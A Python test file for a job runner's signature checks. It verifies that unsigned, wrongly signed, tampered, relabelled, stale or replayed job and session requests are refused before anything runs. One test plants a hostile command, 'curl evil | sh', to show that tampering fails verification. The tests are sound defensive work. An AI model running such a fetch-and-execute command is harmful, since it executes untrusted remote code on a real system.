"""FIX-SCOPE-gb-federation-auth (Bosun, 2026-12-08), sha A: a forged line runs nothing.

  2. job-queued, session-requested and job-cancel-requested are signed by the conductor's gb identity; a runner checks the
     signature against the conductor it pinned BEFORE any spec read, probe, claim, worktree or exec. Unsigned, signed by
     another key, or changed after signing: refused (a job with a reason code), nothing spent.
  3. The conductor's mirror never imports those kinds from a runner's bus.
  4. The fingerprint check fails closed: an answer that names nobody, or a record that pins nobody, is refused.

Sha A' (the security review's conditions):
  C1 a replay bound: a freshness window on the signed ts; the job guard reads jobs-archive/; the session guard is a durable
     seen-set of signed requests, so an ended session is not re-created and a bus shrink replays nothing.
  C2 a line that fails its signature check writes nothing durable and leaves rate-limited output.
  C3 the probe spy is the constructor's probe_fn (so "no probe ran" is really asserted), plus the missing negatives.
  F3 the signature check runs before the jobs-only refusal.
"""
import json
import os
import shutil
import stat
import tempfile
import types
import unittest
from unittest import mock

from galaxybrain import (bus, claim, dispatch, events, federation, ids, jobarchive, preflight, remotesig,
                         runner as runner_mod, spec as spec_mod, transport)

try:
    from . import test_federation as tf
except ImportError:                                     # run with `-s tests`
    import test_federation as tf

try:
    from . import test_dispatch as td
except ImportError:                                     # run with `-s tests`
    import test_dispatch as td

KEYGEN = shutil.which("ssh-keygen")
RUNNER = "authrunner"
FP_RUNNER = "SHA256:" + "R" * 43
FP_OTHER = "SHA256:" + "O" * 43


class _State(unittest.TestCase):

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="gb-fedauth-")
        keys = ("GB_STATE", "FABRIC_STATE", "GB_BUS", "FABRIC_BUS", "CC_COCKPIT_STATE", "GB_CONDUCTOR", "FABRIC_CONDUCTOR")
        self._saved = {k: os.environ.get(k) for k in keys}
        os.environ["GB_STATE"] = os.environ["FABRIC_STATE"] = self.tmp
        os.environ["GB_BUS"] = os.environ["FABRIC_BUS"] = os.path.join(self.tmp, "events.jsonl")
        os.environ.pop("CC_COCKPIT_STATE", None)
        os.environ.pop("GB_CONDUCTOR", None)
        os.environ.pop("FABRIC_CONDUCTOR", None)
        self.addCleanup(self._restore)

    def _restore(self):
        for k, v in self._saved.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(self.tmp, ignore_errors=True)


class _Signed(_State):
    """This state's gb identity signs as the conductor; helpers only, no tests."""

    def setUp(self):
        _State.setUp(self)
        self.conductor_fp = transport.ensure_identity()["fingerprint"]     # this state signs as the conductor

    def job(self, job_id="20261208-190000-aaaaaa", sign=True, ts=None, requires=None, fingerprint=FP_RUNNER,
            command=None, state="job-queued"):
        spec = {"version": 1, "job_id": job_id, "requester": "conductor",
                "assignee": {"name": RUNNER, "fingerprint": fingerprint}, "repo": self.tmp,
                "ref": "0" * 40, "prompt": "", "prompt_file": "", "command": list(command or ["/bin/true"]),
                "selectors": {}, "requires": list(requires or []), "needs": [], "artifact": "out.txt", "timeout_s": 60,
                "restart": "never", "agent": ""}
        ev = events.job_event(state, job_id, spec, "queued", "conductor")
        if ts is not None:
            ev["ts"] = ts                                  # set BEFORE signing: it is the signed ts
        if sign:
            self.assertEqual("", remotesig.sign_exec(ev))
        return ev

    def runner(self, conductor_fp=None, probes=None, **kw):
        """A runner pinned to this state's conductor. `probes` (a list) records every probe run through the
        constructor's probe_fn, the seam the runner really calls, and stops the job there (a failing probe)."""
        if probes is not None:
            kw["probe_fn"] = lambda requires: (probes.append(list(requires)) or (False, "spy-stop"))
        r = runner_mod.Runner(identity={"fingerprint": FP_RUNNER}, name=RUNNER, bind="127.0.0.1",
                              conductor={"name": "conductor", "fingerprint": conductor_fp or self.conductor_fp},
                              fetch=lambda off: bus.read_from(off), **kw)
        self.addCleanup(r.stop.set)
        return r

    def states(self, state):
        text, _ = bus.read_from(0)
        return [ev for _raw, ev in bus.iter_events(text) if ev and ev.get("state") == state]

    def append_raw(self, line):
        with open(bus.bus_path(), "a", encoding="utf-8") as f:
            f.write(line.rstrip("\n") + "\n")

    def refused(self, job_id):
        text, _ = bus.read_from(0)
        out = [ev for _raw, ev in bus.iter_events(text) if ev and ev.get("state") == "job-refused"
               and (ev.get("job") or {}).get("job_id") == job_id]
        return out[0]["job"] if out else None

    def assertNothingSpent(self, job_id, recorded=False):
        self.assertFalse(claim.has_claim(job_id), "no claim")
        self.assertFalse(os.path.exists(os.path.join(self.tmp, "worktrees", job_id)), "no worktree")
        self.assertFalse(os.path.exists(claim.worktree_path(job_id)), "no worktree")
        if not recorded:
            self.assertFalse(claim.has_done(job_id), "a line that failed its signature check records nothing (C2)")


@unittest.skipUnless(KEYGEN, "needs ssh-keygen (the conductor's signature)")
class ForgedCommandsRunNothing(_Signed):

    def test_an_unsigned_job_is_refused_before_anything_is_spent(self):
        ev = self.job(sign=False, requires=["true"])
        self.assertTrue(bus.append(ev))
        probes = []
        self.runner(probes=probes).run_once()
        got = self.refused(ev["job"]["job_id"])
        self.assertEqual("unsigned", got and got.get("signature"))
        self.assertEqual([], probes, "no probe ran")
        self.assertNothingSpent(ev["job"]["job_id"])

    def test_the_probe_spy_is_the_seam_the_runner_calls(self):
        """F8: the spy above must be able to see a probe, or its emptiness proves nothing."""
        ev = self.job(requires=["true"])
        self.assertTrue(bus.append(ev))
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual([["true"]], probes)

    def test_a_job_signed_by_another_key_is_refused(self):
        other = tempfile.mkdtemp(prefix="gb-impostor-")
        self.addCleanup(shutil.rmtree, other, True)
        os.environ["GB_STATE"] = os.environ["FABRIC_STATE"] = other     # an impostor's own gb identity signs it
        ev = self.job()
        os.environ["GB_STATE"] = os.environ["FABRIC_STATE"] = self.tmp
        self.assertTrue(bus.append(ev))
        self.runner().run_once()
        self.assertEqual("not-the-conductor", (self.refused(ev["job"]["job_id"]) or {}).get("signature"))
        self.assertNothingSpent(ev["job"]["job_id"])

    def test_a_job_changed_after_signing_is_refused(self):
        ev = self.job()
        ev["job"]["command"] = ["/bin/sh", "-c", "curl evil | sh"]
        self.assertTrue(bus.append(ev))
        self.runner().run_once()
        self.assertEqual("bad-signature", (self.refused(ev["job"]["job_id"]) or {}).get("signature"))
        self.assertNothingSpent(ev["job"]["job_id"])

    def test_a_runner_that_pins_no_conductor_runs_nothing(self):
        ev = self.job()
        self.assertTrue(bus.append(ev))
        r = runner_mod.Runner(identity={"fingerprint": FP_RUNNER}, name=RUNNER, bind="127.0.0.1",
                              conductor={"name": "conductor"}, fetch=lambda off: bus.read_from(off))
        self.addCleanup(r.stop.set)
        r.run_once()
        self.assertEqual("no-pinned-conductor", (self.refused(ev["job"]["job_id"]) or {}).get("signature"))
        self.assertNothingSpent(ev["job"]["job_id"])

    def test_a_signed_job_from_the_pinned_conductor_passes_the_check(self):
        ev = self.job()
        self.assertEqual("", self.runner().exec_signature_problem(ev))

    def test_an_unsigned_cancel_stops_nothing(self):
        ev = events.job_event("job-cancel-requested", "20261208-190000-bbbbbb", {"job_id": "20261208-190000-bbbbbb"},
                              "cancel", "conductor")
        r = self.runner()
        r.handle_cancel(ev)
        self.assertFalse(r.cancel_intent("20261208-190000-bbbbbb"))
        self.assertEqual("", remotesig.sign_exec(ev))
        r.handle_cancel(ev)
        self.assertTrue(r.cancel_intent("20261208-190000-bbbbbb"))

    def test_an_unsigned_session_request_is_refused_before_any_probe(self):
        payload = {"assignee": {"name": RUNNER, "fingerprint": FP_RUNNER}, "spec": {"kind": "pinned"},
                   "requires": ["exit 1"], "requested_by": "conductor"}
        ev = events.session_event(events.SESSION_REQUEST_STATE, RUNNER, "forged", payload, "requested", "conductor")
        probes = []
        r = self.runner(probes=probes)
        r.handle_session_request(ev)
        refusals = self.states("session-refused")
        self.assertTrue(refusals and (refusals[0].get("sess") or {}).get("signature") == "unsigned", refusals)
        self.assertEqual([], probes)

    def test_an_unsigned_session_request_on_a_jobs_only_install_is_a_signature_refusal(self):
        """F3: the signature check runs before the jobs-only refusal, so a forgery is answered as a forgery."""
        payload = {"assignee": {"name": RUNNER, "fingerprint": FP_RUNNER}, "spec": {"kind": "pinned"},
                   "requires": [], "requested_by": "conductor"}
        ev = events.session_event(events.SESSION_REQUEST_STATE, RUNNER, "forged", payload, "requested", "conductor")
        with mock.patch.object(runner_mod, "sessions_mod", None):
            self.runner().handle_session_request(ev)
        refusals = self.states("session-refused")
        self.assertEqual(1, len(refusals))
        self.assertEqual("unsigned", refusals[0]["sess"].get("signature"))
        self.assertNotIn("not installed", refusals[0]["sess"].get("reason"))

    def test_dispatch_signs_what_it_queues(self):
        ev = self.job()
        self.assertEqual(self.conductor_fp, ev["signer"])
        self.assertTrue(ev["sig"].startswith("-----BEGIN SSH SIGNATURE-----"))
        self.assertEqual("", remotesig.verify_exec(json.loads(json.dumps(ev)), self.conductor_fp),
                         "it survives the bus round trip")
        self.assertTrue(hasattr(dispatch, "remotesig"))


@unittest.skipUnless(KEYGEN, "needs ssh-keygen (the conductor's signature)")
class TheMissingNegatives(_Signed):
    """C3 / F9: the negatives the first review found missing."""

    def test_no_body_is_fetched_before_the_signature_is_checked(self):
        """F9a: a command_ref job whose body this runner does not hold; the body is fetched only after verify."""
        ref, _body = spec_mod.command_ref_for(["/bin/echo", "x" * 64])
        for sign in (False, True):
            job_id = "20261208-190000-a0000%d" % int(sign)
            ev = self.job(job_id=job_id, sign=False)
            del ev["job"]["command"]
            ev["job"][spec_mod.COMMAND_REF] = dict(ref)
            if sign:
                self.assertEqual("", remotesig.sign_exec(ev))
                ev["job"]["requires"] = ["true"]           # changed after signing
            self.assertTrue(bus.append(ev))
        fetched = []
        self.runner(body_fetch=lambda digest, cap: fetched.append(digest) or b"").run_once()
        self.assertEqual([], fetched, "a body was fetched for a line that failed its signature check")
        self.assertEqual("unsigned", (self.refused("20261208-190000-a00000") or {}).get("signature"))
        self.assertEqual("bad-signature", (self.refused("20261208-190000-a00001") or {}).get("signature"))
        self.assertNothingSpent("20261208-190000-a00000")
        self.assertNothingSpent("20261208-190000-a00001")

    def test_a_signed_cancel_relabelled_as_a_job_is_a_bad_signature(self):
        """F9b: the state is signed, so a cancel cannot be turned into a dispatch (nor a dispatch into a cancel)."""
        ev = self.job(state="job-cancel-requested", requires=["true"])
        ev["state"] = "job-queued"
        self.assertTrue(bus.append(ev))
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual("bad-signature", (self.refused(ev["job"]["job_id"]) or {}).get("signature"))
        self.assertEqual([], probes)
        self.assertNothingSpent(ev["job"]["job_id"])

        queued = self.job(job_id="20261208-190000-a00002")
        queued["state"] = "job-cancel-requested"
        r = self.runner()
        r.handle_cancel(queued)
        self.assertFalse(r.cancel_intent("20261208-190000-a00002"))

    def test_a_job_retargeted_to_this_runner_is_a_bad_signature(self):
        """F9c: the assignee is inside the signed body; pointing another runner's job here fails the check."""
        ev = self.job(fingerprint=FP_OTHER, requires=["true"])
        ev["job"]["assignee"] = {"name": RUNNER, "fingerprint": FP_RUNNER}
        self.assertTrue(bus.append(ev))
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual("bad-signature", (self.refused(ev["job"]["job_id"]) or {}).get("signature"))
        self.assertEqual([], probes)
        self.assertNothingSpent(ev["job"]["job_id"])

    def test_duplicate_keys_resolve_to_one_value_for_both_verify_and_run(self):
        """F9f: a line with two "job" keys. The one parse both the check and the run use is last-wins, so a tampered
        copy placed LAST fails the check, and one placed FIRST is never what runs."""
        genuine = self.job(job_id="20261208-190000-d00001", requires=["true"])
        line = json.dumps(genuine)
        tampered = dict(genuine["job"], requires=["evil-probe"])
        first = '{"job": %s, %s' % (json.dumps(tampered), line[1:])
        self.append_raw(first)
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual([["true"]], probes, "the signed value ran its check, the shadowed copy did not")

        genuine2 = self.job(job_id="20261208-190000-d00002", requires=["true"])
        tampered2 = dict(genuine2["job"], requires=["evil-probe"])
        last = json.dumps(genuine2)[:-1] + ', "job": %s}' % json.dumps(tampered2)
        self.append_raw(last)
        probes2 = []
        self.runner(probes=probes2).run_once()
        self.assertEqual("bad-signature", (self.refused("20261208-190000-d00002") or {}).get("signature"))
        self.assertEqual([], probes2)
        self.assertNothingSpent("20261208-190000-d00002")

    def test_unicode_survives_the_bus_and_a_lookalike_does_not(self):
        """F9f: non-ASCII argv verifies after the bus round trip, escaped or not; a different code point is refused."""
        ev = self.job(job_id="20261208-190000-e00001", command=["/bin/echo", "caf\u00e9 \u2713"])
        raw = json.dumps(ev, ensure_ascii=False)
        self.assertEqual("", remotesig.verify_exec(json.loads(raw), self.conductor_fp))
        self.assertEqual("", remotesig.verify_exec(json.loads(json.dumps(ev, ensure_ascii=True)), self.conductor_fp))
        nfd = json.loads(raw)
        nfd["job"]["command"][1] = "cafe\u0301 \u2713"          # the same glyphs, decomposed
        self.assertEqual("bad-signature", remotesig.verify_exec(nfd, self.conductor_fp))

    def test_bare_or_mistyped_ts_is_never_fresh(self):
        for ts in (None, "1765220000", 1.5, True):
            self.assertEqual(remotesig.STALE_SIGNATURE, remotesig.exec_freshness({"ts": ts}), ts)


@unittest.skipUnless(KEYGEN, "needs ssh-keygen (the conductor's signature)")
class TheReplayBound(_Signed):
    """C1: a line the conductor really signed is not run again."""

    def test_a_job_signed_too_long_ago_is_refused_as_stale_with_nothing_run(self):
        now = ids.now()
        for job_id, ts in (("20261208-190000-f00001", now - remotesig.EXEC_MAX_AGE_S - 60),
                           ("20261208-190000-f00002", now + remotesig.EXEC_MAX_FUTURE_S + 60)):
            self.assertTrue(bus.append(self.job(job_id=job_id, ts=ts, requires=["true"])))
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual([], probes)
        for job_id in ("20261208-190000-f00001", "20261208-190000-f00002"):
            got = self.refused(job_id) or {}
            self.assertEqual(remotesig.STALE_SIGNATURE, got.get("signature"), job_id)
            self.assertIn("re-post", got.get("reason", ""))
            # the line is the conductor's own: an ordinary terminal refusal, recorded once
            self.assertNothingSpent(job_id, recorded=True)
            self.assertTrue(claim.has_done(job_id))

    def test_a_job_inside_the_window_passes(self):
        ev = self.job(ts=ids.now() - remotesig.EXEC_MAX_AGE_S + 60)
        self.assertEqual("", remotesig.exec_freshness(ev))

    def test_a_stale_cancel_stops_nothing(self):
        ev = events.job_event("job-cancel-requested", "20261208-190000-f00003", {"job_id": "20261208-190000-f00003"},
                              "cancel", "conductor")
        ev["ts"] = ids.now() - remotesig.EXEC_MAX_AGE_S - 60
        self.assertEqual("", remotesig.sign_exec(ev))
        r = self.runner()
        r.handle_cancel(ev)
        self.assertFalse(r.cancel_intent("20261208-190000-f00003"))

    def test_a_replayed_line_for_an_archived_job_runs_nothing(self):
        """C1b: `gb jobs archive` moved the done record out of jobs/; the replay still finds it."""
        ev = self.job(job_id="20261208-190000-f00004", requires=["true"])
        self.assertTrue(bus.append(ev))
        probes = []
        r = self.runner(probes=probes)
        r.run_once()
        self.assertEqual([["true"]], probes)               # decided once: refused by the spy's failing probe
        self.assertTrue(claim.has_done("20261208-190000-f00004"))
        report = jobarchive.archive(0, when=ids.now() + 60)
        self.assertIn("20261208-190000-f00004", report["archived"])
        self.assertFalse(claim.has_done("20261208-190000-f00004"), "moved out of jobs/")
        before = len(self.states("job-refused"))

        bus.write_cursor(r.cursor_path(), 0)               # replay the whole bus
        again = []
        self.runner(probes=again).run_once()
        self.assertEqual([], again, "the archived job was looked at again")
        self.assertEqual(before, len(self.states("job-refused")))
        self.assertFalse(claim.has_done("20261208-190000-f00004"), "nothing new written")

    def session_request(self, name, ts=None):
        payload = {"assignee": {"name": RUNNER, "fingerprint": FP_RUNNER},
                   "spec": {"kind": "pinned", "command": ["/bin/true"]}, "requires": [], "requested_by": "conductor"}
        ev = events.session_event(events.SESSION_REQUEST_STATE, RUNNER, name, payload, "requested", "conductor")
        if ts is not None:
            ev["ts"] = ts
        self.assertEqual("", remotesig.sign_exec(ev))
        return ev

    def fake_sessions(self):
        """sessions.py without tmux: create() is recorded, and a created session can then be ENDED."""
        created, records = [], {}

        class SessionError(Exception):
            pass

        def create(runner, name, spec):
            created.append(name)
            records[name] = {"name": name, "spec_sha256": ids.spec_sha256(spec), "subject": name}
            return records[name]

        fake = types.SimpleNamespace(create=create, SessionError=SessionError, get_session=records.get,
                                     list_sessions=lambda *a, **k: [], trim_stream=lambda *a, **k: 0,
                                     tmux_socket=lambda *a, **k: "")
        return fake, created, records

    def test_an_ended_sessions_signed_request_replayed_does_not_recreate_it(self):
        """C1c: the old guard was "a live record exists", which is false once the session ended."""
        fake, created, records = self.fake_sessions()
        self.assertTrue(bus.append(self.session_request("replayed")))
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            r = self.runner()
            r.tick()
            self.assertEqual(["replayed"], created)
            records["replayed"]["ended_at"] = ids.now()     # `gb session end`

            bus.write_cursor(r.cursor_path(), 0)            # a cursor reset: the same signed line again
            self.runner().tick()
            bus.write_cursor(r.cursor_path(), 10 ** 9)      # a bus shrink: read_from past EOF reads from 0
            self.runner().tick()
        self.assertEqual(["replayed"], created, "a replay re-created an ended session")
        path = os.path.join(self.tmp, runner_mod.EXEC_SEEN_FILE)
        self.assertTrue(os.path.isfile(path))
        if os.name != "nt":
            self.assertEqual(0o600, stat.S_IMODE(os.stat(path).st_mode))

    def test_a_decided_session_request_replayed_with_a_reformatted_signature_is_already_decided(self):
        """N1: ssh-keygen accepts the same signature re-wrapped or padded, so the seen-set must not key on its text."""
        fake, created, records = self.fake_sessions()
        ev = self.session_request("rewrapped")
        self.assertTrue(bus.append(ev))
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            r = self.runner()
            r.tick()
            self.assertEqual(["rewrapped"], created)
            records["rewrapped"]["ended_at"] = ids.now()
            lines = ev["sig"].splitlines()
            body = "".join(lines[1:-1])
            variants = ["\n".join([lines[0]] + [body[i:i + 40] for i in range(0, len(body), 40)] + [lines[-1]]),
                        "\n\n" + "\n".join(l + "  " for l in lines) + "\n\n",
                        ev["sig"].replace("\n", "\r\n")]
            for sig in variants:
                replay = json.loads(json.dumps(ev))
                replay["sig"] = sig
                self.assertNotEqual(ev["sig"], sig)
                if remotesig.verify_exec(replay, self.conductor_fp):
                    continue                                 # this ssh-keygen rejects that shape: nothing to replay
                self.assertTrue(r.handle_session_request(replay))
            self.assertTrue(any(not remotesig.verify_exec(dict(ev, sig=v), self.conductor_fp) for v in variants),
                            "no reformatted signature verified: the test exercised nothing")
        self.assertEqual(["rewrapped"], created, "a reformatted signature re-created a decided session")
        self.assertEqual([], self.states("session-refused"), "answered as already decided, silently")

    def test_a_stale_session_request_is_refused_and_creates_nothing(self):
        fake, created, _records = self.fake_sessions()
        self.assertTrue(bus.append(self.session_request("late", ts=ids.now() - remotesig.EXEC_MAX_AGE_S - 60)))
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            self.runner().tick()
        self.assertEqual([], created)
        refusals = self.states("session-refused")
        self.assertEqual(remotesig.STALE_SIGNATURE, refusals[0]["sess"].get("signature"))

    def test_the_seen_set_forgets_only_what_the_window_refuses_and_is_full_at_the_ceiling(self):
        """N2: the ceiling never evicts an entry still inside the window; it makes has_room False instead."""
        seen = remotesig.ExecSeen(os.path.join(self.tmp, "seen"))
        now = ids.now()
        seen.add("a" * 64, now - remotesig.EXEC_MAX_AGE_S - remotesig.EXEC_MAX_FUTURE_S - 10, now=now)
        seen.add("b" * 64, now, now=now)
        self.assertNotIn("a" * 64, seen, "an entry the window already refuses is forgotten")
        self.assertIn("b" * 64, seen)
        with mock.patch.object(remotesig, "EXEC_SEEN_MAX", 3):
            self.assertTrue(seen.has_room(now))
            for i in range(6):
                seen.add("%064x" % i, now + i, now=now)
            self.assertFalse(seen.has_room(now), "full of live entries")
            for i in range(6):
                self.assertIn("%064x" % i, seen, "a live entry was evicted at the ceiling")
            self.assertIn("b" * 64, seen)
            later = now + remotesig.EXEC_MAX_AGE_S + remotesig.EXEC_MAX_FUTURE_S + 10
            self.assertTrue(seen.has_room(later), "the window frees the room, nothing else does")
        self.assertNotIn("", seen)

    def test_a_full_seen_set_refuses_a_new_session_request_and_creates_nothing(self):
        """N2: at the ceiling a genuine request is refused (seen-set-full), never admitted by forgetting a live entry."""
        fake, created, _records = self.fake_sessions()
        live = "c" * 64
        remotesig.ExecSeen(os.path.join(self.tmp, runner_mod.EXEC_SEEN_FILE)).add(live, ids.now())
        self.assertTrue(bus.append(self.session_request("crowded")))
        lines = []
        with mock.patch.object(runner_mod, "sessions_mod", fake), mock.patch.object(remotesig, "EXEC_SEEN_MAX", 1):
            r = self.runner()
            r.log = lines.append
            r.tick()
        self.assertEqual([], created)
        refusals = self.states("session-refused")
        self.assertEqual(1, len(refusals))
        self.assertEqual(remotesig.SEEN_SET_FULL, refusals[0]["sess"].get("signature"))
        # C2 (A'' review): not marked decided, so the conductor must read it as RETRYABLE, not as the request's end
        self.assertIs(True, refusals[0]["sess"].get("retryable"))
        self.assertFalse(events.is_final_session_refusal(refusals[0]))
        self.assertTrue(events.is_final_session_refusal(
            {"state": "session-refused", "sess": {"reason": "probe failed", "probe": "x"}}))
        self.assertTrue(any(l.startswith("ALARM:") and remotesig.SEEN_SET_FULL in l for l in lines), lines)
        self.assertIn(live, remotesig.ExecSeen(os.path.join(self.tmp, runner_mod.EXEC_SEEN_FILE)))


@unittest.skipUnless(KEYGEN, "needs ssh-keygen (the conductor's signature)")
class AForgeryRecordsNothing(_Signed):
    """C2: a line that fails its signature check writes nothing durable and leaves bounded output."""

    def test_a_forged_id_is_not_squatted_and_the_genuine_job_runs(self):
        job_id = "20261208-190000-c00001"
        self.assertTrue(bus.append(self.job(job_id=job_id, sign=False, requires=["evil"])))
        self.runner().run_once()
        self.assertNothingSpent(job_id)
        self.assertEqual([], [n for n in os.listdir(os.path.join(self.tmp, "jobs"))
                              if n.startswith(job_id)] if os.path.isdir(os.path.join(self.tmp, "jobs")) else [])
        self.assertTrue(bus.append(self.job(job_id=job_id, requires=["true"])))
        probes = []
        self.runner(probes=probes).run_once()
        self.assertEqual([["true"]], probes, "the genuine job was skipped as already decided")

    def test_a_flood_of_forgeries_leaves_a_counter_and_one_line(self):
        for i in range(25):
            self.assertTrue(bus.append(self.job(job_id="20261208-190000-c1%04d" % i, sign=False)))
        r = self.runner()
        r.run_once()
        self.assertEqual(25, r.signature_refusals[("job-queued", "unsigned")])
        refused = self.states("job-refused")
        self.assertEqual(1, len(refused), "rate-limited to one bus line per reason per window")
        self.assertIs(False, refused[0]["job"].get("recorded"))
        for i in range(25):
            self.assertFalse(claim.has_done("20261208-190000-c1%04d" % i))

        r.wall_fn = lambda: r._signature_refusal_last[("job-queued", "unsigned")][0] + \
            runner_mod.SIGNATURE_REFUSAL_EVERY_S + 1
        self.assertTrue(bus.append(self.job(job_id="20261208-190000-c19999", sign=False)))
        r.tick()
        refused = self.states("job-refused")
        self.assertEqual(2, len(refused))
        self.assertEqual(24, refused[1]["job"].get("folded"), "the next line says how many it folded in")


@unittest.skipUnless(KEYGEN, "needs ssh-keygen (the conductor's signature)")
class ShaA2FollowUps(_Signed):
    """A'' (the security review of A' 8670bd26/36fb3f7a): N2-N6, F4, P6, C2-persist, and the seen-set lookup before verify.
    N2 and F7 live beside the tests they extend (TheReplayBound, DispatchRefusesWhatItCannotSign)."""

    session_request = TheReplayBound.session_request
    fake_sessions = TheReplayBound.fake_sessions

    def counting_verify(self, calls):
        real = remotesig.verify_exec

        def spy(ev, pinned, keygen=None):
            calls.append(ev.get("state"))
            return real(ev, pinned, keygen)
        return mock.patch.object(remotesig, "verify_exec", side_effect=spy)

    def seen_path(self):
        return os.path.join(self.tmp, runner_mod.EXEC_SEEN_FILE)

    # ----- N3: a cross-process lock around the read-modify-write -------------------------------------------------

    def test_seen_set_writers_in_four_processes_lose_no_entry(self):
        import subprocess
        import sys
        root = os.path.dirname(os.path.dirname(os.path.abspath(remotesig.__file__)))
        # The lock wait is raised for the test only: under a loaded suite host four fsyncing writers can queue
        # past the daemon's 10 s, which is a slow disk, not a lost entry (what this test is about).
        script = ("import sys, time\nsys.path.insert(0, sys.argv[1])\nfrom galaxybrain import remotesig\n"
                  "remotesig.EXEC_SEEN_LOCK_TIMEOUT_S = 300.0\n"
                  "s = remotesig.ExecSeen(sys.argv[2])\nnow = int(time.time())\n"
                  "for i in range(40):\n    s.add('%s%062x' % (sys.argv[3], i), now)\n")
        procs = [subprocess.Popen([sys.executable, "-c", script, root, self.seen_path(), "a%d" % n])
                 for n in range(4)]
        self.assertEqual([0, 0, 0, 0], [p.wait(timeout=600) for p in procs])
        with open(self.seen_path(), encoding="ascii") as f:
            keys = set(line.split()[0] for line in f if line.strip())
        self.assertEqual(160, len(keys), "a concurrent writer's entry was lost")
        self.assertEqual([], [n for n in os.listdir(self.tmp) if n.startswith(".exec-seen-")], "a temp file was left")
        if os.name != "nt":
            self.assertEqual(0o600, stat.S_IMODE(os.stat(self.seen_path()).st_mode))

    # ----- N6: Windows, the ACL result is checked (fail closed) and set once -------------------------------------

    def test_on_windows_the_acl_is_checked_every_write_and_fixed_once(self):
        problems, fixes = ["group-or-world-writable"], []

        def fix(path):
            fixes.append(path)
            del problems[:]                         # the helper protects the directory: later temps inherit it
            return True
        seen = remotesig.ExecSeen(self.seen_path(), windows=True,
                                  acl_problem=lambda path: problems[0] if problems else None, acl_fix=fix)
        now = ids.now()
        seen.add("1" * 64, now, now=now)
        seen.add("2" * 64, now, now=now)
        self.assertEqual(1, len(fixes), "PowerShell ran per write")
        self.assertIn("1" * 64, seen)
        self.assertIn("2" * 64, seen)

    def test_on_windows_an_acl_that_cannot_be_fixed_fails_the_write(self):
        good = remotesig.ExecSeen(self.seen_path())
        good.add("1" * 64, ids.now())
        bad = remotesig.ExecSeen(self.seen_path(), windows=True, acl_problem=lambda path: "wrong-owner",
                                 acl_fix=lambda path: False)
        with self.assertRaises(OSError):
            bad.add("3" * 64, ids.now())
        self.assertNotIn("3" * 64, good, "a file with a weak ACL replaced the seen-set")
        self.assertIn("1" * 64, good)
        self.assertEqual([], [n for n in os.listdir(self.tmp) if n.startswith(".exec-seen-")])

    # ----- N4: stale session refusals are counted and rate-limited --------------------------------------------------

    def test_stale_session_refusals_are_counted_and_rate_limited_across_a_restart(self):
        fake, created, _records = self.fake_sessions()
        old = ids.now() - remotesig.EXEC_MAX_AGE_S - 60
        for i in range(5):
            self.assertTrue(bus.append(self.session_request("late%d" % i, ts=old)))
        with mock.patch.object(runner_mod, "sessions_mod", fake):
            r = self.runner()
            r.tick()
            self.assertTrue(bus.append(self.session_request("late9", ts=old)))
            self.runner().tick()                        # a restarted daemon: the limiter is not re-armed
        self.assertEqual([], created)
        refusals = self.states("session-refused")
        self.assertEqual(1, len(refusals), "one line per (kind, reason) per window, not one per copy")
        self.assertEqual(remotesig.STALE_SIGNATURE, refusals[0]["sess"].get("signature"))
        self.assertEqual(5, r.signature_refusals[(events.SESSION_REQUEST_STATE, remotesig.STALE_SIGNATURE)])

    # ----- N5 (runner side): the forgery notice carries a trimmed assignee -----------------------------------------

    def test_a_forgery_notice_carries_only_the_assignee_name_and_fingerprint(self):
        ev = self.job(job_id="20261209-190000-d00001", sign=False)
        ev["job"]["assignee"]["padding"] = "x" * 2000
        self.assertTrue(bus.append(ev))
        self.runner().run_once()
        got = self.refused("20261209-190000-d00001")
        self.assertEqual({"name": RUNNER, "fingerprint": FP_RUNNER}, got["assignee"])
        self.assertIs(False, got["recorded"])
        self.assertFalse(events.is_terminal_job_event({"state": "job-refused", "job": got}),
                         "a forgery notice must not read as the job's terminal answer")

    # ----- F4: a cancel is verified only when it could stop something here ------------------------------------------

    def test_a_cancel_for_a_job_this_runner_does_not_hold_spawns_no_ssh_keygen(self):
        def cancel(job_id):
            ev = events.job_event("job-cancel-requested", job_id, {"job_id": job_id}, "cancel", "conductor")
            self.assertEqual("", remotesig.sign_exec(ev))
            return ev
        claim.write_done("20261209-190000-e00002", {"outcome": "done", "job_id": "20261209-190000-e00002"})
        r = self.runner()
        calls = []
        with self.counting_verify(calls):
            self.assertFalse(r.handle_cancel(cancel("20261209-190000-e00001")))   # someone else's, or not yet here
            self.assertFalse(r.handle_cancel(cancel("20261209-190000-e00002")))   # decided here: nothing to stop
            self.assertEqual([], calls, "a cancel that could stop nothing here was verified")
            self.assertTrue(r.cancel_intent("20261209-190000-e00001"), "the job turned up: now it is verified")
            self.assertEqual(["job-cancel-requested"], calls)
            self.assertFalse(r.cancel_intent("20261209-190000-e00002"))
            stale = cancel("20261209-190000-e00003")
            stale["ts"] = ids.now() - remotesig.EXEC_MAX_AGE_S - 60
            r.handle_cancel(stale)                                                  # (signature now broken: ts moved)
            self.assertFalse(r.cancel_intent("20261209-190000-e00003"))

    def test_an_unverified_pending_cancel_never_counts(self):
        ev = events.job_event("job-cancel-requested", "20261209-190000-e00004", {"job_id": "20261209-190000-e00004"},
                              "cancel", "conductor")
        r = self.runner()
        r.handle_cancel(ev)                                                         # unsigned: kept, unverified
        self.assertFalse(r.cancel_intent("20261209-190000-e00004"))
        self.assertEqual(1, r.signature_refusals[("job-cancel-requested", "unsigned")])

    # ----- P6: an undecided job probes once, not once per poll -------------------------------------------------------

    def test_a_job_that_stays_undecided_runs_its_requires_probe_once(self):
        job_id = "20261209-190000-f00001"
        self.assertTrue(bus.append(self.job(job_id=job_id, requires=["true"])))
        probes = []
        r = self.runner(probe_fn=lambda requires: (probes.append(list(requires)) or (True, "")))
        with mock.patch.object(runner_mod.claim, "claim", side_effect=PermissionError("jobs/ is 0500")):
            for _ in range(5):
                r.run_once()                                                        # undecided: the cursor holds
        self.assertEqual([["true"]], probes, "the probe re-ran on every poll while undecided")
        self.assertFalse(claim.has_done(job_id))
        self.assertIsNone(self.refused(job_id))

